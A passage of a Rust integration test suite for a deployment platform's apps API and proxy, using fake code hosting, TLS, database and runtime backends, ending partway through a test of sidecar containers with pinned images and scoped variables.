//! roll apps end to end in process: `/v1/apps` and the waking proxy on SQLite, with the fake
//! runtime and builder (no Docker), a fake roll code and a fake DNS.

use apps_control::integrations::{Landing, NoSecrets, Revision, Sources, StaticDns};
use apps_control::runtime::fake::{Fake, FakeState};
use apps_control::store::{Sealer, Store};
use apps_control::{Apps, AppsConfig, Deps};
use async_trait::async_trait;
use axum::body::Body;
use axum::http::{Request, StatusCode};
use http_body_util::BodyExt;
use parking_lot::Mutex;
use serde_json::{Value, json};
use std::collections::BTreeMap;
use std::path::Path;
use std::sync::Arc;
use std::sync::atomic::Ordering;
use std::time::{Duration, Instant};
use tower::ServiceExt;

#[path = "common/storage.rs"]
mod storage;

/// A roll code with one repo whose `main` moves when a test pushes.
#[derive(Default)]
struct FakeCode {
    files: Mutex<BTreeMap<String, String>>,
    /// The paths each push changed.
    pushed: Mutex<BTreeMap<String, Vec<String>>>,
    head: Mutex<(String, String)>,
    landings: Mutex<Vec<Landing>>,
    /// Commit statuses roll apps posted: (sha, context, state).
    statuses: Mutex<Vec<(String, String, String)>>,
    /// What a commit's checks say (CI).
    ci: Mutex<Option<apps_control::integrations::Ci>>,
    /// `acme/site`'s gitlinks: a path and the commit it pins.
    links: Mutex<BTreeMap<String, String>>,
    /// Its other repos: whether each is public, and its files.
    others: Mutex<BTreeMap<String, OtherRepo>>,
}

/// Whether a repo is public, and its files.
type OtherRepo = (bool, BTreeMap<String, String>);

impl FakeCode {
    fn push(&self, sha: &str, message: &str, files: &[(&str, &str)]) {
        self.pushed.lock().insert(sha.to_string(), files.iter().map(|(k, _)| k.to_string()).collect());
        for (k, v) in files {
            self.files.lock().insert(k.to_string(), v.to_string());
        }
        *self.head.lock() = (sha.to_string(), message.to_string());
        let mut l = self.landings.lock();
        let seq = l.len() as i64 + 1;
        l.push(Landing { seq, repo: "acme/site".into(), branch: "main".into(), revision: Revision { sha: sha.into(), message: message.into() }, author: Some("Ada Lovelace".into()) });
    }
}

#[async_trait]
impl Sources for FakeCode {
    async fn resolve(&self, repo: &str, _branch: Option<&str>) -> anyhow::Result<Revision> {
        anyhow::ensure!(repo == "acme/site", "no repo {repo}");
        let (sha, message) = self.head.lock().clone();
        Ok(Revision { sha, message })
    }
    async fn default_branch(&self, _repo: &str) -> anyhow::Result<String> {
        Ok("main".into())
    }
    async fn revision(&self, repo: &str, rev: &str) -> anyhow::Result<Revision> {
        if rev == "HEAD" {
            return self.resolve(repo, None).await;
        }
        Ok(Revision { sha: rev.to_string(), message: format!("at {rev}") })
    }
    async fn read_file(&self, _repo: &str, _revision: &str, path: &str) -> anyhow::Result<Option<Vec<u8>>> {
        Ok(self.files.lock().get(path).map(|v| v.as_bytes().to_vec()))
    }
    async fn gitlink(&self, repo: &str, _revision: &str, path: &str) -> anyhow::Result<Option<String>> {
        Ok(self.links.lock().get(path).filter(|_| repo == "acme/site").cloned())
    }
    fn git_base(&self) -> Option<String> {
        Some("https://code.test/git".into())
    }
    async fn public(&self, repo: &str) -> anyhow::Result<bool> {
        Ok(self.others.lock().get(repo).is_some_and(|(p, _)| *p))
    }
    async fn materialize(&self, repo: &str, _revision: &str, dir: &Path) -> anyhow::Result<()> {
        if repo != "acme/site" {
            let files = self.others.lock().get(repo).map(|(_, f)| f.clone()).ok_or_else(|| anyhow::anyhow!("no repo {repo}"))?;
            for (k, v) in files {
                std::fs::write(dir.join(k), v)?;
            }
            return Ok(());
        }
        // A gitlink is an empty directory, as roll code writes it.
        for p in self.links.lock().keys() {
            std::fs::create_dir_all(dir.join(p))?;
        }
        for (k, v) in self.files.lock().iter() {
            let p = dir.join(k);
            std::fs::create_dir_all(p.parent().unwrap())?;
            match v.strip_prefix("symlink:") {
                Some(target) => std::os::unix::fs::symlink(target, p)?,
                None => std::fs::write(p, v)?,
            }
        }
        Ok(())
    }
    async fn commits(&self, _repo: &str, from: &str, to: &str, limit: usize) -> anyhow::Result<Option<(Vec<apps_control::integrations::CommitInfo>, bool)>> {
        // Its landings are its history, oldest first.
        let l = self.landings.lock();
        let Some(end) = l.iter().position(|x| x.revision.sha == to) else { return Ok(None) };
        let start = l.iter().position(|x| x.revision.sha == from);
        let mut out: Vec<_> = l[start.map_or(0, |s| s + 1)..=end].iter().rev().map(|x| apps_control::integrations::CommitInfo { sha: x.revision.sha.clone(), summary: x.revision.message.clone(), author: x.author.clone().unwrap_or_default() }).collect();
        out.truncate(limit);
        Ok(Some((out, start.is_some())))
    }
    async fn landings(&self, after: i64, limit: usize) -> anyhow::Result<Vec<Landing>> {
        Ok(self.landings.lock().iter().filter(|l| l.seq > after).take(limit).cloned().collect())
    }
    async fn head(&self) -> anyhow::Result<i64> {
        Ok(self.landings.lock().len() as i64)
    }
    /// The paths `to`'s push changed, matched as `dir/**` prefixes (roll code's real matcher is
    /// CODEOWNERS', tested there).
    async fn set_status(&self, _repo: &str, sha: &str, st: &apps_control::integrations::CommitStatus) -> anyhow::Result<()> {
        self.statuses.lock().push((sha.to_string(), st.context.clone(), st.state.to_string()));
        Ok(())
    }
    async fn ci(&self, _repo: &str, _sha: &str) -> anyhow::Result<apps_control::integrations::Ci> {
        Ok(self.ci.lock().clone().unwrap_or(apps_control::integrations::Ci::None))
    }
    async fn touches(&self, _repo: &str, _from: &str, to: &str, patterns: &[String]) -> anyhow::Result<bool> {
        let changed = self.pushed.lock().get(to).cloned().unwrap_or_default();
        Ok(self.any_path_matches(patterns, &changed))
    }
    fn any_path_matches(&self, patterns: &[String], paths: &[String]) -> bool {
        paths.iter().any(|f| patterns.iter().any(|p| f.starts_with(p.trim_end_matches("**"))))
    }
}

/// A certificate provider that records what it was told (Cloudflare for SaaS's shape: it says
/// where a certificate is when asked).
#[derive(Default)]
struct FakeTls {
    calls: Mutex<Vec<String>>,
    issued: Mutex<Vec<String>>,
    /// Hosts whose certificate failed, and why.
    failed: Mutex<Vec<(String, String)>>,
    /// It can issue a wildcard's certificate (DNS-01).
    dns01: std::sync::atomic::AtomicBool,
}

#[async_trait]
impl apps_control::integrations::DomainTls for FakeTls {
    fn wildcards(&self) -> bool {
        self.dns01.load(Ordering::SeqCst)
    }
    async fn ensure(&self, host: &str) -> anyhow::Result<Option<(apps_control::model::TlsStatus, Option<String>)>> {
        self.calls.lock().push(format!("ensure {host}"));
        if let Some((_, why)) = self.failed.lock().iter().find(|(h, _)| h == host) {
            return Ok(Some((apps_control::model::TlsStatus::Failed, Some(why.clone()))));
        }
        Ok(Some(match self.issued.lock().iter().any(|h| h == host) {
            true => (apps_control::model::TlsStatus::Issued, None),
            false => (apps_control::model::TlsStatus::Pending, Some("waiting for HTTP validation".into())),
        }))
    }
    async fn remove(&self, host: &str) -> anyhow::Result<()> {
        self.calls.lock().push(format!("remove {host}"));
        Ok(())
    }
}

/// Two Postgres projects a service can link, `main` and `orders`, whose variables are read
/// fresh; and a search cluster, `logs`, that makes each link an API key of its own (in rolld:
/// roll secrets' search provider, through search's keys route).
struct FakeResources;

/// The roles the fake made and ended for data copies, and the extensions it made for them, in
/// order.
static COPY_LOGINS: Mutex<Vec<String>> = Mutex::new(Vec::new());
/// What followed copies did to `orders` (subscribed, set its sequences, unsubscribed), in order.
static FOLLOWS: Mutex<Vec<String>> = Mutex::new(Vec::new());
/// The tools' image the fake names for `main`: pinned, as rolld's is.
const COPY_IMAGE: &str = "postgres:17.11-alpine@sha256:eee6c6e1b0894fa4fe0075eb054af9fd1cf39a35321c2d4110626cfe506411fb";
/// What the fake branched and deleted for environments' own data, in order.
static BRANCHED: Mutex<Vec<String>> = Mutex::new(Vec::new());
/// What the fake made and revoked for `logs` links, in order.
static MINTED: Mutex<Vec<String>> = Mutex::new(Vec::new());
/// While set, a `logs` link waits (a while at most) for a second one to reach the provider too,
/// so two requests racing to make one link both get there whatever the machine's load.
/// The options each link was made with (a search key's indices and access).
static LINK_OPTIONS: Mutex<Vec<Value>> = Mutex::new(Vec::new());
static RACING: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
/// `orders`' owner role's password (empty: `pw`), which a rotation changes in place.
static ORDERS_PW: Mutex<String> = Mutex::new(String::new());
static ROTATED: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
/// A key whose revocation fails this many more times (its product down).
static UNLINK_FAILS: Mutex<Option<(String, usize)>> = Mutex::new(None);
static RACE: std::sync::LazyLock<tokio::sync::Barrier> = std::sync::LazyLock::new(|| tokio::sync::Barrier::new(2));
/// What the fake rewound for rollbacks with their data, as whom, in order.
static REWOUND: Mutex<Vec<String>> = Mutex::new(Vec::new());
/// While set, a rewind waits (10 s at most) once it has said it began (`REWINDING`).
static REWIND_HOLD: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
static REWINDING: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
/// While set, a held rewind never returns (rolld died in it: whether the product rewound is
/// unknown); `REWIND_DIED` says one did.
static REWIND_DIES: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
static REWIND_DIED: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

#[async_trait]
impl apps_control::integrations::Resources for FakeResources {
    /// `main`'s WAL position and the time for `cache`, as rolld reads them.
    async fn restore_point(&self, kind: apps_control::model::LinkKind, r#ref: &str, branch: Option<&str>) -> anyhow::Result<Option<apps_control::model::RestorePoint>> {
        let at = code_sql::now_ms() / 1000;
        let lsn = (kind == apps_control::model::LinkKind::Postgres).then(|| format!("0/{:X}", code_sql::now_ms()));
        let branch = branch.map(str::to_string).or_else(|| lsn.as_ref().map(|_| format!("br_{ref}")));
        Ok(Some(apps_control::model::RestorePoint { kind, r#ref: r#ref.to_string(), branch, at, lsn, timeline: lsn_timeline(kind), error: None }))
    }

    /// Bob may rewind Postgres but not Redis (roll-access says so in rolld).
    async fn may_rewind(&self, who: &apps_control::integrations::Acting, p: &apps_control::model::RestorePoint) -> bool {
        !(*who == apps_control::integrations::Acting::Person("usr_bob".into()) && p.kind == apps_control::model::LinkKind::Redis)
    }

    async fn rewind(&self, who: &apps_control::integrations::Acting, p: &apps_control::model::RestorePoint, backup: &str) -> anyhow::Result<String> {
        REWINDING.store(true, Ordering::SeqCst);
        for _ in 0..1000 {
            if REWIND_DIES.load(Ordering::SeqCst) {
                REWIND_DIED.store(true, Ordering::SeqCst);
                std::future::pending::<()>().await;
            }
            if !REWIND_HOLD.load(Ordering::SeqCst) {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        REWOUND.lock().push(format!("{} {} as {}", p.label(), p.lsn.clone().unwrap_or_else(|| p.at.to_string()), who.as_kept()));
        Ok(format!("{}:{backup}", p.r#ref))
    }

    async fn link_vars(&self, kind: apps_control::model::LinkKind, r#ref: &str) -> anyhow::Result<Vec<(String, String)>> {
        match (kind.as_str(), r#ref) {
            ("postgres", "main") => Ok(vec![("DATABASE_URL".into(), "postgres://app:pw@db.roll.test:5432/main".into())]),
            ("postgres", "orders") => Ok(vec![("DATABASE_URL".into(), format!("postgres://app:{}@db.roll.test:5432/orders", orders_pw()))]),
            ("redis", "cache") => Ok(vec![("REDIS_URL".into(), "redis://default:rd-pw-cache@redis.roll.test:6379".into())]),
            _ => anyhow::bail!("no {} {ref}", kind.as_str()),
        }
    }

    /// A data copy's own role on `main` (a Postgres 17), never the link's `app` login: named
    /// first, then made.
    async fn copy_login_reserve(&self, kind: apps_control::model::LinkKind, r#ref: &str, app_roles: &[String]) -> anyhow::Result<Option<String>> {
        if (kind.as_str(), r#ref) != ("postgres", "main") {
            return Ok(None);
        }
        let mut made = COPY_LOGINS.lock();
        let role = format!("roll_copy{}", made.iter().filter(|m| m.starts_with("named ")).count());
        made.push(format!("named {role} for {}", app_roles.join(",")));
        Ok(Some(role))
    }

    async fn copy_login(&self, _kind: apps_control::model::LinkKind, _ref: &str, kept: &str, _ttl_minutes: u64) -> anyhow::Result<apps_control::integrations::CopyLogin> {
        COPY_LOGINS.lock().push(format!("made {kept}"));
        Ok(apps_control::integrations::CopyLogin { url: format!("postgres://{kept}:role-pw-{kept}@db.roll.test:5432/main"), kept: kept.to_string(), image: Some(COPY_IMAGE.into()) })
    }

    /// The source's extensions, made by the database's owner; it has no `postgis`.
    async fn copy_extensions(&self, _kind: apps_control::model::LinkKind, _ref: &str, kept: &str, extensions: &[(String, String)]) -> anyhow::Result<Option<Vec<(String, String)>>> {
        let unmade: Vec<(String, String)> = extensions.iter().filter(|(n, _)| n == "postgis").map(|(n, _)| (n.clone(), "roll Postgres doesn't have it".to_string())).collect();
        if unmade.is_empty() {
            COPY_LOGINS.lock().push(format!("extensions {} for {kept}", extensions.iter().map(|(n, s)| format!("{s}.{n}")).collect::<Vec<_>>().join(",")));
        }
        Ok(Some(unmade))
    }

    async fn end_copy_login(&self, _kind: apps_control::model::LinkKind, _ref: &str, kept: &str) -> anyhow::Result<()> {
        COPY_LOGINS.lock().push(format!("ended {kept}"));
        Ok(())
    }

    /// A followed copy's subscription on `orders`: recorded, and 72 bytes behind while it's there.
    async fn copy_subscribe(&self, _kind: apps_control::model::LinkKind, r#ref: &str, name: &str, publication: &str, source: &apps_control::integrations::FollowSource) -> anyhow::Result<()> {
        FOLLOWS.lock().push(format!("subscribe {ref} {name} {publication} at {}:{}", source.hostaddr, source.port));
        Ok(())
    }

    async fn copy_unsubscribe(&self, _kind: apps_control::model::LinkKind, r#ref: &str, name: &str) -> anyhow::Result<()> {
        FOLLOWS.lock().push(format!("unsubscribe {ref} {name}"));
        Ok(())
    }

    async fn copy_subscription(&self, _kind: apps_control::model::LinkKind, _ref: &str, name: &str) -> anyhow::Result<Option<apps_control::integrations::Subscription>> {
        let there = FOLLOWS.lock().iter().rev().find(|l| l.contains(name)).is_some_and(|l| l.starts_with("subscribe "));
        Ok(there.then(|| apps_control::integrations::Subscription { enabled: true, worker: true, received_lsn: Some("0/16B3F48".into()), applied_lsn: Some("0/16B3F00".into()), behind_bytes: Some(72), last_message_at: Some(1), apply_errors: 0 }))
    }

    async fn copy_sequences(&self, _kind: apps_control::model::LinkKind, r#ref: &str, values: &[(String, String, i64)]) -> anyhow::Result<apps_control::integrations::SequencesSet> {
        FOLLOWS.lock().push(format!("sequences {ref} {}", values.iter().map(|(s, n, v)| format!("{s}.{n}={v}")).collect::<Vec<_>>().join(",")));
        Ok(apps_control::integrations::SequencesSet { set: values.len() as u64, ..Default::default() })
    }

    /// roll's own databases answer at `db.roll.test`, by name.
    async fn roll_database(&self, url: &url::Url) -> Option<String> {
        (url.host_str() == Some("db.roll.test")).then(|| url.path().trim_start_matches('/').to_string())
    }

    /// `orders` can't be made ready (its compute is down, say): a line in the deploy's log.
    async fn before_deploy(&self, kind: apps_control::model::LinkKind, r#ref: &str) -> anyhow::Result<()> {
        anyhow::ensure!((kind.as_str(), r#ref) != ("postgres", "orders"), "its owner role couldn't take what was made as the superuser");
        Ok(())
    }

    async fn link(&self, kind: apps_control::model::LinkKind, r#ref: &str, service: &str, options: &apps_control::integrations::LinkOptions) -> anyhow::Result<Option<apps_control::integrations::Minted>> {
        LINK_OPTIONS.lock().push(serde_json::Value::Object(options.clone()));
        if (kind.as_str(), r#ref) != ("search", "logs") {
            return Ok(None);
        }
        // A provider takes a moment: two requests at once both get here.
        if RACING.load(Ordering::SeqCst) {
            let _ = tokio::time::timeout(Duration::from_secs(10), RACE.wait()).await;
        }
        let mut m = MINTED.lock();
        let key = format!("key{}", m.len());
        m.push(format!("link {service} {key}"));
        let vars = vec![("ELASTICSEARCH_URL".into(), "https://logs.search.roll.test".into()), ("ELASTICSEARCH_API_KEY".into(), format!("{key}-secret"))];
        Ok(Some(apps_control::integrations::Minted { vars, kept: format!("key:{key}") }))
    }

    /// `orders`' role gets a new password at once (`main` is another's to rotate here).
    async fn rotate(&self, kind: apps_control::model::LinkKind, r#ref: &str) -> anyhow::Result<Option<apps_control::integrations::Rotated>> {
        if (kind.as_str(), r#ref) != ("postgres", "orders") {
            return Ok(None);
        }
        let old = orders_pw();
        let new = format!("pw{}", ROTATED.fetch_add(1, Ordering::SeqCst) + 1);
        *ORDERS_PW.lock() = new.clone();
        Ok(Some(apps_control::integrations::Rotated { kept: format!("sessions:{old}"), undo: format!("{old} {new}") }))
    }

    async fn unrotate(&self, _kind: apps_control::model::LinkKind, _ref: &str, undo: &str) -> anyhow::Result<Option<String>> {
        let (old, new) = undo.split_once(' ').unwrap();
        if orders_pw() != new {
            return Ok(None);
        }
        *ORDERS_PW.lock() = old.to_string();
        Ok(Some(format!("sessions:{new}")))
    }

    async fn unlink(&self, kind: apps_control::model::LinkKind, _ref: &str, kept: &str) -> anyhow::Result<()> {
        // A rotated role's: its old password's sessions end.
        if kind == apps_control::model::LinkKind::Postgres {
            MINTED.lock().push(format!("end {kept}"));
            return Ok(());
        }
        let key = kept.trim_start_matches("key:");
        if let Some((k, n)) = UNLINK_FAILS.lock().as_mut()
            && k == key
            && *n > 0
        {
            *n -= 1;
            anyhow::bail!("the product is down");
        }
        MINTED.lock().push(format!("unlink {key}"));
        Ok(())
    }

    /// A Postgres project's branch named `name`, with a login of its own.
    async fn branch(&self, kind: apps_control::model::LinkKind, r#ref: &str, name: &str) -> anyhow::Result<Option<apps_control::integrations::Minted>> {
        if kind != apps_control::model::LinkKind::Postgres {
            return Ok(None);
        }
        BRANCHED.lock().push(format!("branch {ref} {name}"));
        Ok(Some(apps_control::integrations::Minted { vars: vec![("DATABASE_URL".into(), format!("postgres://branch:own@db.roll.test:5432/{ref}?branch={name}"))], kept: json!({"id": format!("br_{name}"), "name": name, "kept": "pw"}).to_string() }))
    }

    async fn unbranch(&self, _kind: apps_control::model::LinkKind, _ref: &str, kept: &str) -> anyhow::Result<()> {
        let kept: Value = serde_json::from_str(kept)?;
        BRANCHED.lock().push(format!("unbranch {}", kept["name"].as_str().unwrap_or_default()));
        Ok(())
    }

    async fn backlog(&self, stream: &str, _group: &str) -> anyhow::Result<u64> {
        anyhow::ensure!(stream == "st_ag2345678abc", "no stream {stream}");
        Ok(BACKLOG.load(Ordering::SeqCst))
    }

    async fn depth(&self, vhost: &str, queue: &str) -> anyhow::Result<u64> {
        DEPTH_READ.lock().push(vhost.to_string());
        anyhow::ensure!(queue == "jobs", "no queue {queue}");
        Ok(DEPTH.load(Ordering::SeqCst))
    }

    /// A Sidekiq queue's list holds `REDIS_DEPTH`; each of its due sets one job.
    async fn redis_length(&self, redis: &str, what: &apps_control::model::RedisLength) -> anyhow::Result<u64> {
        use apps_control::model::RedisLength;
        REDIS_READ.lock().push(format!("{redis} {what:?}"));
        if REDIS_DOWN.load(Ordering::SeqCst) {
            REDIS_FAILED.fetch_add(1, Ordering::SeqCst);
            anyhow::bail!("connection refused");
        }
        Ok(match what {
            RedisLength::List(k) if k == "queue:default" => REDIS_DEPTH.load(Ordering::SeqCst),
            RedisLength::Due(_) => 1,
            RedisLength::List(_) => 0,
        })
    }
}

fn orders_pw() -> String {
    Some(ORDERS_PW.lock().clone()).filter(|p| !p.is_empty()).unwrap_or_else(|| "pw".into())
}

/// The fake stream's consumer group lag (a scaling worker's test sets it).
static BACKLOG: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
static DEPTH: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
/// The vhosts whose depth was read.
static DEPTH_READ: Mutex<Vec<String>> = Mutex::new(Vec::new());
/// The fake Redis queue's length, what was read there, and whether it answers.
static REDIS_DEPTH: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
static REDIS_READ: Mutex<Vec<String>> = Mutex::new(Vec::new());
static REDIS_DOWN: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
/// Reads refused while it was down: counted before the read returns, so never fewer than the
/// failed reads scaling has seen.
static REDIS_FAILED: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);

struct World {
    apps: Arc<Apps>,
    api: axum::Router,
    public: axum::Router,
    fake: Arc<Fake>,
    code: Arc<FakeCode>,
    dns: Arc<StaticDns>,
    tls: Arc<FakeTls>,
    project: String,
    ws: Arc<roll_workspace::Workspace>,
    cfg: AppsConfig,
    objects: bool,
    _dir: tempfile::TempDir,
}

impl World {
    /// rolld restarted: this `Apps` stops tending anything (what it ran keeps running, as a
    /// killed rolld's containers do) and a new one opens the same store and runtime, adopting
    /// what it finds.
    async fn restart(&mut self) {
        self.apps.shutdown().await;
        let apps = open_apps(self._dir.path(), self.cfg.clone(), self.objects, self.fake.clone(), self.code.clone(), self.dns.clone(), self.tls.clone(), self.ws.clone(), |_| {});
        (self.api, self.public) = (apps_control::api::router(apps.clone()), apps_control::public::router(apps.clone()));
        self.apps = apps;
    }
}

/// A route's raw answer (not JSON): its status and bytes.
async fn call_raw(r: &axum::Router, method: &str, path: &str) -> (StatusCode, Vec<u8>) {
    let resp = r.clone().oneshot(Request::builder().method(method).uri(path).body(Body::empty()).unwrap()).await.unwrap();
    (resp.status(), resp.into_body().collect().await.unwrap().to_bytes().to_vec())
}

/// No project secrets, but a `roll://` reference binds (to the operator, as roll secrets binds
/// the operator's): for what only needs one stored.
struct BindsRefs;

#[async_trait]
impl apps_control::integrations::SecretSource for BindsRefs {
    fn name(&self) -> &'static str {
        "fake"
    }
    async fn resolve(&self, _: &str, _: &str, _: &str) -> anyhow::Result<Vec<apps_control::integrations::SecretVar>> {
        Ok(Vec::new())
    }
    async fn bind_ref(&self, _: apps_control::integrations::Asker<'_>, _: &str, _: &str, _: &str) -> anyhow::Result<String> {
        Ok("operator".into())
    }
    async fn bind_ref_runtime(&self, _: apps_control::integrations::Asker<'_>, _: &str, _: &str, _: &str, env: &str) -> anyhow::Result<String> {
        Ok(format!("operator@runtime:{env}"))
    }
}

async fn world() -> World {
    world_with(|_| {}).await
}

async fn world_with(setup: impl FnOnce(&mut AppsConfig)) -> World {
    world_full(setup, false, |_| {}).await
}

/// `objects`: a directory as object storage (log chunks, volume backups).
async fn world_full(setup: impl FnOnce(&mut AppsConfig), objects: bool, deps_setup: impl FnOnce(&mut Deps)) -> World {
    let dir = tempfile::tempdir().unwrap();
    let ws = Arc::new(roll_workspace::Workspace::open(&code_sql::Target::Sqlite(dir.path().join("ws.db")), Default::default()).unwrap());
    let project = ws.create("", "acme", "", None).unwrap().id;
    let fake = Fake::new();
    let code = Arc::new(FakeCode::default());
    code.push("a1a1a1a1a1a1", "first", &[("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#), ("server.js", "require('http')")]);
    let dns = Arc::new(StaticDns::default());
    let tls = Arc::new(FakeTls::default());
    let mut cfg = AppsConfig::new(dir.path().to_path_buf());
    cfg.live.worker_grace = Duration::from_millis(20);
    cfg.live.probe_every = Duration::from_millis(2);
    cfg.live.loopback_grace = Duration::ZERO;
    cfg.live.drain = Duration::from_millis(50);
    cfg.supersede_every = Duration::from_millis(50);
    cfg.notify_every = Duration::from_millis(20);
    // Long: a change that forgets to drop a host's cached answer fails here, not by luck.
    cfg.host_ttl = Duration::from_secs(30);
    cfg.drain_linger = Duration::from_millis(50);
    cfg.drain_key_grace = Duration::from_millis(50);
    cfg.otlp_base = Some("http://127.0.0.1:7070".into());
    cfg.allow_private = true;
    setup(&mut cfg);
    let apps = open_apps(dir.path(), cfg.clone(), objects, fake.clone(), code.clone(), dns.clone(), tls.clone(), ws.clone(), deps_setup);
    World { api: apps_control::api::router(apps.clone()), public: apps_control::public::router(apps.clone()), apps, fake, code, dns, tls, project, ws, cfg, objects, _dir: dir }
}

/// An `Apps` on the store in `dir`, started.
#[allow(clippy::too_many_arguments)]
fn open_apps(dir: &std::path::Path, cfg: AppsConfig, objects: bool, fake: Arc<Fake>, code: Arc<FakeCode>, dns: Arc<StaticDns>, tls: Arc<FakeTls>, ws: Arc<roll_workspace::Workspace>, deps_setup: impl FnOnce(&mut Deps)) -> Arc<Apps> {
    let db = code_sql::Db::open_sqlite(&dir.join("apps.db"), code_sql::SqliteOptions { readers: 2, cache_kib: 1024 }).unwrap();
    let store = Store::new(db, Sealer::new("0123456789abcdef0123456789abcdef").unwrap()).unwrap();
    let cluster = roll_cluster::Cluster::join(Box::new(roll_cluster::Memory::solo()), roll_cluster::ClusterConfig::new("n1", "http://127.0.0.1:1", b"0123456789abcdef".to_vec())).unwrap();
    let mut deps = Deps {
        runtime: fake.clone(),
        builder: fake.clone(),
        sources: Some(code.clone()),
        secrets: Arc::new(NoSecrets),
        resources: Arc::new(FakeResources),
        resolver: dns.clone(),
        tls: tls.clone(),
        objects: objects.then(|| pg_storage::Objects::new(&pg_storage::StorageConfig::Local(dir.join("objects"))).unwrap()),
        cluster,
        workspace: Some(ws.clone()),
    };
    deps_setup(&mut deps);
    let apps = Apps::new(cfg, store, deps);
    apps.start();
    apps
}

async fn call(r: &axum::Router, method: &str, path: &str, body: Option<Value>) -> (StatusCode, Value) {
    let req = Request::builder().method(method).uri(path).header("content-type", "application/json");
    let req = req.body(body.map(|b| Body::from(b.to_string())).unwrap_or_else(Body::empty)).unwrap();
    let resp = r.clone().oneshot(req).await.unwrap();
    let status = resp.status();
    let b = resp.into_body().collect().await.unwrap().to_bytes();
    (status, serde_json::from_slice(&b).unwrap_or(Value::Null))
}

async fn visit(w: &World, host: &str, path: &str) -> (StatusCode, Value) {
    let req = Request::builder().uri(path).header("host", host).body(Body::empty()).unwrap();
    let resp = w.public.clone().oneshot(req).await.unwrap();
    let status = resp.status();
    let b = resp.into_body().collect().await.unwrap().to_bytes();
    (status, serde_json::from_slice(&b).unwrap_or(Value::Null))
}

/// Visit until `dep` answers: a deployment reads as active at its switch, and its instances
/// take the requests a moment after (about 4 s at most).
async fn visit_deployment(w: &World, host: &str, dep: &str) -> (StatusCode, Value) {
    let mut last = (StatusCode::NOT_FOUND, Value::Null);
    for _ in 0..800 {
        last = visit(w, host, "/").await;
        if last.1["deployment"] == dep {
            break;
        }
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    last
}

/// GET `path` until `pred` holds of its answer (about 4 s at most).
async fn get_until(api: &axum::Router, path: &str, pred: impl Fn(&Value) -> bool) -> Value {
    let deadline = Instant::now() + Duration::from_secs(20);
    while Instant::now() < deadline {
        let (_, v) = call(api, "GET", path, None).await;
        if pred(&v) {
            return v;
        }
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    panic!("{path} never got there")
}

/// Wait for a deployment to finish; its final state.
async fn settled(w: &World, svc: &str, env: &str, dep: &str) -> Value {
    let deadline = Instant::now() + Duration::from_secs(60);
    while Instant::now() < deadline {
        let (_, d) = call(&w.api, "GET", &format!("/v1/apps/services/{svc}/environments/{env}/deploys/{dep}"), None).await;
        if !["queued", "building", "deploying"].contains(&d["status"].as_str().unwrap_or("")) {
            return d;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    panic!("{dep} didn't finish");
}

fn host(url: &Value) -> String {
    url.as_str().unwrap().trim_start_matches("https://").trim_start_matches("http://").split(':').next().unwrap().to_string()
}

async fn image_service(w: &World, name: &str, run: Value) -> (Value, Value) {
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": name, "source": {"kind": "image", "image": "nginx:1.27"}, "run": run }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap();
    let latest = svc["environments"][0]["latest"]["id"].as_str().unwrap().to_string();
    let d = settled(w, id, "production", &latest).await;
    (svc, d)
}

/// Sidecars (Cloud Run's, Fly's): containers beside each instance, their images pinned with the
/// deployment, each given its own settings and only the variables it names.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn sidecars_run_beside_each_instance_with_only_what_they_name() {
    let w = world().await;
    let proxy = json!({"name": "db-proxy", "image": "cloud-sql-proxy:2", "env": {"PORT": "5432"}, "variables": ["DATABASE_URL", "MISSING"], "memory_mb": 256});
    let make = |name: &str, run: Value| json!({ "project": w.project, "name": name, "source": {"kind": "image", "image": "nginx:1.27"}, "run": run, "variables": {"DATABASE_URL": "postgres://u:p@db/x", "STRIPE_KEY": "sk_live"} });
    assert_eq!(call(&w.api, "POST", "/v1/apps/services", Some(make("bad", json!({"port": 80, "sidecars": [proxy, proxy]})))).await.0, StatusCode::BAD_REQUEST, "names are unique");
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(make("api", json!({"port": 80, "min_instances": 1, "sidecars": [proxy]})))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let mut inst = None;
    for _ in 0..200 {
        inst = w.fake.instances(&id).into_iter().find(|(_, _, st)| *st == FakeState::Running).map(|(n, _, _)| n);
        if inst.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let inst = inst.expect("an instance runs");
    let spec = w.fake.spec(&inst).unwrap();
    let sc = &spec.sidecars[0];
    assert_eq!((sc.name.as_str(), sc.memory_mb, sc.cpu), ("db-proxy", 256, 0.25));
    // Pinned with the deployment (stored with it): a rollback or a redeploy runs the same one.
    assert_eq!(sc.image, format!("cloud-sql-proxy:2@sha256:{}", "0".repeat(64)));
    // Its own setting and the variable it named; not the app's others, nor one that isn't set.
    let mut names: Vec<&str> = sc.vars.iter().map(|(k, _)| k.as_str()).collect();
    names.sort();
    assert_eq!(names, ["DATABASE_URL", "PORT"]);
    // Its output in the environment's log under its own container's name.
    let log = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/logs"), None).await.1;
    let line = log.as_array().unwrap().iter().find(|l| l["text"].as_str().is_some_and(|t| t.starts_with("sidecar db-proxy running"))).unwrap_or_else(|| panic!("{log}"));
